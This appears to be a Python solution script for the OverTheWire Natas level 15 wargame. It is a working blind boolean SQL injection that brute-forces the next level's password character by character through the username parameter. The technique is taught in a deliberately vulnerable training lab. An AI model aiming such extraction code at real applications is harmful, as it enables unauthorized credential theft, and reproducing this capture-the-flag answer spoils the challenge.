
import requests
import string
from getpass import getpass

URL = "http://natas15.natas.labs.overthewire.org/index.php"
USERNAME = "natas15"

PASSWORD = getpass("Enter your Natas 15 login password: ")

CHARACTERS = string.ascii_letters + string.digits
PASSWORD_LENGTH = 32

session = requests.Session()
session.auth = (USERNAME, PASSWORD)


def test_character(position, character):
    payload = (
        f'natas16" AND BINARY SUBSTRING(password,{position},1)'
        f'="{character}" #'
    )

    response = session.get(
        URL,
        params={"username": payload},
        timeout=15
    )

    response.raise_for_status()

    if "This user exists." in response.text:
        return True

    if "This user doesn't exist." in response.text:
        return False

    raise RuntimeError(
        "Unexpected response. Check the login password "
        "and connection to the Natas 15 website."
    )


def main():
    print("\nStarting Natas 15 password recovery...\n")

    recovered_password = ""

    for position in range(1, PASSWORD_LENGTH + 1):
        found = False

        for character in CHARACTERS:
            if test_character(position, character):
                recovered_password += character
                print(
                    f"Character {position:02d}: {character} "
                    f"| Password so far: {recovered_password}",
                    flush=True
                )
                found = True
                break

        if not found:
            print(f"\nNo matching character at position {position}.")
            print("Partial password:", recovered_password)
            return

    print("\n" + "=" * 50)
    print("NATAS 16 PASSWORD:", recovered_password)
    print("=" * 50)


if __name__ == "__main__":
    main()
